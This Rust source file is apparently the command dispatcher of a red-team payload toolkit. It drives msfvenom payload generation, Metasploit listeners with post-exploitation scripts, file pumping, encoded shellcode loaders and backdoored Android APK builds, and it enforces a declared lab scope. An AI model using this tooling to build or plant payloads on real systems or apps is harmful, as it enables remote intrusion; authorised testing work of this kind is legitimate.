use std::path::{Path, PathBuf};

use serde_json::json;
use thetustrat::apk::{self, KeystoreRef, Via};
use thetustrat::apktool;
use thetustrat::audit;
use thetustrat::config::{Config, RunContext};
use thetustrat::cpp::{self, BuildSpec};
use thetustrat::error::FatratError;
use thetustrat::flutter;
use thetustrat::iocs::{self, IocFormat};
use thetustrat::listener::{self, ListenerSpec};
use thetustrat::manifest::Manifest;
use thetustrat::msfvenom::{self, Artifact};
use thetustrat::post::{self, PostOptions};
use thetustrat::pump;
use thetustrat::scope::Scope;
use thetustrat::spec::{self, Injection, PayloadSpec, RouteId};
use thetustrat::verify::{self, ArtifactKind};

use super::{ApkArgs, AuditArgs, BuildArgs, IocsArgs, ListenArgs, PayloadArgs, PostArgs, PumpArgs};
use crate::cli::{Outcome, Run};

pub(crate) fn context(
    home: &Path,
    output_dir: Option<&PathBuf>,
    timeout: Option<(&str, u64)>,
) -> Result<RunContext, FatratError> {
    let mut config = Config::load(home)?;
    if let Some(dir) = output_dir {
        config.output_dir = dir.clone();
    }
    if let Some((tool, secs)) = timeout {
        config.timeouts.insert(tool.into(), secs);
    }
    RunContext::new(home, &config)
}

fn planned(artifact: Artifact, rc: Option<String>) -> Run {
    Run {
        artifact,
        manifest: None,
        rc,
        launched: None,
    }
}

async fn recorded(
    ctx: RunContext,
    mut manifest: Manifest,
    artifact: Artifact,
    tool_names: &[&str],
) -> Result<Run, FatratError> {
    manifest.push(&artifact)?;
    let path = manifest.finish(&ctx, tool_names).await?;
    Ok(Run {
        artifact,
        manifest: Some(path),
        rc: None,
        launched: None,
    })
}

fn enforce_scope(home: &Path, lhost: &spec::Lhost) -> Result<(), FatratError> {
    if let Some(scope) = thetustrat::scope::Scope::load(home)? {
        scope.allow_lhost(lhost)?;
    }
    Ok(())
}

pub(crate) async fn payload(args: &PayloadArgs, home: &Path) -> Result<Outcome, FatratError> {
    let lhost = spec::resolve_lhost(spec::parse_lhost(&args.lhost)?)?;
    enforce_scope(home, &lhost)?;
    let spec = PayloadSpec {
        route: args.route,
        lhost,
        lport: args.lport,
        encoder: args.encoder,
        out: args.out.clone(),
        injection: args.template.clone().map(|template| Injection {
            template,
            keep: args.keep,
        }),
        profile: args.profile.clone(),
    };
    let manifest = Manifest::new(serde_json::to_value(&spec).map_err(crate::cli::json_err)?);
    let ctx = context(
        home,
        args.output_dir.as_ref(),
        args.timeout.map(|secs| (msfvenom::DEP, secs)),
    )?;
    let artifact = msfvenom::generate(&ctx, &spec, args.dry_run).await?;
    let run = if args.dry_run {
        planned(artifact, None)
    } else {
        recorded(ctx, manifest, artifact, &[msfvenom::DEP]).await?
    };
    Ok(Outcome::Run(run))
}

pub(crate) async fn listen(args: &ListenArgs, home: &Path) -> Result<Outcome, FatratError> {
    let lhost = spec::resolve_lhost(spec::parse_lhost(&args.lhost)?)?;
    enforce_scope(home, &lhost)?;
    let mut spec = ListenerSpec::new(args.route, lhost.clone(), args.lport, args.exit_on_session);
    spec.profile = args.profile.clone();
    let name = args
        .name
        .clone()
        .unwrap_or_else(|| format!("{}_{}", args.route.name(), args.lport));
    listener::check_name(&name)?;
    let ctx = context(
        home,
        args.output_dir.as_ref(),
        args.timeout.map(|secs| (listener::DEP, secs)),
    )?;
    let autorun_path = args.autorun.map(|script| post::rc_path(&ctx, script, None));
    let rc = listener::render_rc_with_autorun(&spec, autorun_path.as_deref())?;
    let manifest = Manifest::new(json!({
        "route": args.route,
        "lhost": lhost,
        "lport": args.lport,
        "name": name,
        "launch": args.launch && !args.dry_run,
        "exit_on_session": args.exit_on_session,
        "autorun": args.autorun,
    }));
    let post_opts = PostOptions {
        session: None,
        lhost: Some(lhost),
        lport: Some(args.lport),
        rhosts: args.rhosts,
    };
    if args.dry_run {
        let rc = match args.autorun {
            Some(script) => format!(
                "{rc}\n# autorun script:\n{}",
                post::render(script, &post_opts)?
            ),
            None => rc,
        };
        return Ok(Outcome::Run(planned(
            Artifact {
                path: listener::rc_path(&ctx, &name),
                kind: ArtifactKind::Text,
                argv: Vec::new(),
                bytes: None,
                sha256: None,
            },
            Some(rc),
        )));
    }
    if let Some(script) = args.autorun {
        post::write_rc(&ctx, script, &post_opts, None)?;
    }
    let mut artifact = listener::write_rendered(&ctx, &rc, &name)?;
    let launched = if args.launch {
        Some(listener::launch(&ctx, &artifact.path).await?.checked()?)
    } else {
        None
    };
    if let Some(out) = &launched {
        artifact.argv = out.argv.clone();
    }
    let mut run = recorded(ctx, manifest, artifact, &[listener::DEP]).await?;
    run.launched = launched;
    Ok(Outcome::Run(run))
}

/// Lab inventory audit: a scope-guarded exposure scan, reported as a manifest artifact.
pub(crate) async fn audit_cmd(args: &AuditArgs, home: &Path) -> Result<Outcome, FatratError> {
    let scope = Scope::load(home)?.ok_or_else(|| FatratError::Spec {
        field: "/scope".into(),
        value: String::new(),
        reason: "no scope.toml: the audit refuses to run without a declared lab scope".into(),
    })?;
    let plan = audit::ScanPlan::build(
        &args.cidr,
        &args.ports,
        args.max_hosts,
        args.max_connections,
        args.rate,
        args.timeout_ms,
    )?;
    let findings = audit::scan(&plan, Some(&scope)).await?;
    let report = json!({
        "cidr": args.cidr,
        "ports": args.ports,
        "targets": plan.targets.len(),
        "findings": findings,
    });
    let ctx = context(home, None, None)?;
    let dir = ctx.out_dir.join("audit");
    std::fs::create_dir_all(&dir)?;
    let path = dir.join("report.json");
    std::fs::write(
        &path,
        serde_json::to_string_pretty(&report)
            .map_err(|e| FatratError::Tool(format!("serializing the audit report: {e}")))?,
    )?;
    let verified = verify::verify_artifact(&path, ArtifactKind::Text)?;
    let artifact = Artifact {
        path,
        kind: ArtifactKind::Text,
        argv: Vec::new(),
        bytes: Some(verified.bytes),
        sha256: Some(verified.sha256),
    };
    let manifest = Manifest::new(json!({
        "audit": args.cidr,
        "ports": args.ports,
        "targets": plan.targets.len(),
    }));
    Ok(Outcome::Run(recorded(ctx, manifest, artifact, &[]).await?))
}

/// Read-only indicator surface: the presets, their YARA rule and their credential list.
pub(crate) async fn iocs_cmd(args: &IocsArgs, _home: &Path) -> Result<Outcome, FatratError> {
    let Some(name) = args.preset.clone() else {
        return Ok(Outcome::Json(json!({ "presets": iocs::presets() })));
    };
    match args.format {
        IocFormat::Json => Ok(Outcome::Json(
            serde_json::to_value(iocs::preset(&name)?).map_err(crate::cli::json_err)?,
        )),
        IocFormat::Yara => Ok(Outcome::Text(iocs::yara(&name)?.to_owned())),
        IocFormat::Credentials => {
            let rows: Vec<serde_json::Value> = iocs::credentials(&name)?
                .iter()
                .map(|c| json!({ "user": c.user, "password": c.password, "weight": c.weight }))
                .collect();
            Ok(Outcome::Json(json!({ "credentials": rows })))
        }
    }
}

pub(crate) async fn post_cmd(args: &PostArgs, home: &Path) -> Result<Outcome, FatratError> {
    let Some(script) = args.script else {
        return Ok(Outcome::Json(serde_json::to_value(post::list()).map_err(
            |e| FatratError::Tool(format!("serializing post catalog: {e}")),
        )?));
    };
    let lhost = args
        .lhost
        .as_deref()
        .map(spec::parse_lhost)
        .transpose()?
        .map(spec::resolve_lhost)
        .transpose()?;
    let opts = PostOptions {
        session: args.session,
        lhost,
        lport: args.lport,
        rhosts: args.rhosts,
    };
    let rc = post::render(script, &opts)?;
    let ctx = context(home, args.output_dir.as_ref(), None)?;
    let path = post::rc_path(&ctx, script, args.name.as_deref());
    let manifest = Manifest::new(json!({
        "post": script,
        "session": args.session,
        "lhost": opts.lhost,
        "lport": args.lport,
        "rhosts": args.rhosts,
        "intrusive": script.intrusive(),
    }));
    if args.dry_run {
        return Ok(Outcome::Run(planned(
            Artifact {
                path,
                kind: ArtifactKind::Text,
                argv: Vec::new(),
                bytes: None,
                sha256: None,
            },
            Some(rc),
        )));
    }
    let artifact = post::write_rc(&ctx, script, &opts, args.name.as_deref())?;
    let mut run = recorded(ctx, manifest, artifact, &[listener::DEP]).await?;
    run.rc = Some(rc);
    Ok(Outcome::Run(run))
}

pub(crate) async fn pump_cmd(args: &PumpArgs, home: &Path) -> Result<Outcome, FatratError> {
    let out = args.out.clone().unwrap_or_else(|| pumped_name(&args.input));
    let argv = vec![
        "thetustrat".to_owned(),
        "pump".to_owned(),
        args.input.display().to_string(),
        "--target".to_owned(),
        args.target.to_string(),
        "--max".to_owned(),
        args.max.to_string(),
    ];
    let ctx = context(home, None, None)?;
    let manifest = Manifest::new(json!({
        "input": args.input,
        "target": args.target,
        "max": args.max,
    }));
    if args.dry_run {
        let _ = pump::validate(&args.input, args.target, args.max)
            .map_err(|e| FatratError::Tool(e.to_string()))?;
        let kind = crate::cli::identify(&std::fs::read(&args.input)?);
        return Ok(Outcome::Run(planned(
            Artifact {
                path: out,
                kind,
                argv,
                bytes: None,
                sha256: None,
            },
            None,
        )));
    }
    let (input, target, max) = (args.input.clone(), args.target, args.max);
    let pumped = tokio::task::spawn_blocking(move || pump::pump(&input, target, &out, max))
        .await
        .map_err(|e| FatratError::Tool(format!("pump task: {e}")))?
        .map_err(|e| FatratError::Tool(e.to_string()))?;
    let inspected = crate::cli::inspect(&pumped.path)?;
    let artifact = Artifact {
        path: pumped.path,
        kind: inspected.kind,
        argv,
        bytes: Some(inspected.verified.bytes),
        sha256: Some(inspected.verified.sha256),
    };
    Ok(Outcome::Run(recorded(ctx, manifest, artifact, &[]).await?))
}

fn pumped_name(input: &Path) -> PathBuf {
    let name = input.file_name().unwrap_or_default().to_string_lossy();
    let (stem, ext) = match name.rsplit_once('.') {
        Some((stem, ext)) if !stem.is_empty() => (stem, format!(".{ext}")),
        _ => (name.as_ref(), String::new()),
    };
    input.with_file_name(format!("{stem}.pumped{ext}"))
}

pub(crate) async fn build_cmd(args: &BuildArgs, home: &Path) -> Result<Outcome, FatratError> {
    let mut spec = BuildSpec::new(args.target, args.encoder, args.out.clone());
    if !args.badchars.is_empty() {
        spec.badchars = args.badchars.clone();
    }
    spec.seed = args.seed;
    let dep = cpp::deps(args.target)?;
    let manifest = Manifest::new(json!({
        "build": format!("{spec:?}"),
        "shellcode": args.shellcode,
    }));
    let ctx = context(
        home,
        args.output_dir.as_ref(),
        args.timeout.map(|secs| (dep.name.as_str(), secs)),
    )?;
    let artifact = cpp::build(&ctx, &spec, &args.shellcode, args.dry_run).await?;
    let run = if args.dry_run {
        planned(artifact, None)
    } else {
        recorded(ctx, manifest, artifact, &[dep.name.as_str()]).await?
    };
    Ok(Outcome::Run(run))
}

fn secret(env: &str) -> Result<String, FatratError> {
    thetustrat::secret::env_secret(env)
}

pub(crate) async fn apk_cmd(args: &ApkArgs, home: &Path) -> Result<Outcome, FatratError> {
    let store_pass = secret(&args.store_pass_env)?;
    let key_pass = match &args.key_pass_env {
        Some(env) => secret(env)?,
        None => store_pass.clone(),
    };
    let keystore = KeystoreRef {
        path: args.keystore.clone(),
        alias: args.ks_alias.clone(),
        store_pass,
        key_pass,
    };
    let spec = PayloadSpec {
        route: RouteId::AndroidApkRaw,
        lhost: spec::resolve_lhost(spec::parse_lhost(&args.lhost)?)?,
        lport: args.lport,
        encoder: None,
        out: args.out.clone(),
        injection: None,
        profile: None,
    };
    let manifest = Manifest::new(json!({
        "route": spec.route,
        "lhost": spec.lhost,
        "lport": args.lport,
        "via": format!("{:?}", args.via),
        "keystore": args.keystore,
    }));
    let ctx = context(home, args.output_dir.as_ref(), None)?;
    let artifact = match args.via {
        Via::Apktool => {
            let input = args.input.clone().ok_or_else(|| FatratError::Spec {
                field: "/input".into(),
                value: "apktool".into(),
                reason: "--via apktool needs --input <apk>".into(),
            })?;
            apktool::build(&ctx, &spec, keystore, &input).await?
        }
        Via::Flutter => apk::build_carrier(&ctx, &spec, Via::Flutter, keystore).await?,
    };
    let deps: &[&str] = match args.via {
        Via::Apktool => &["apktool", "apksigner", "aapt2", "zipalign"],
        Via::Flutter => flutter::DEPS,
    };
    Ok(Outcome::Run(recorded(ctx, manifest, artifact, deps).await?))
}
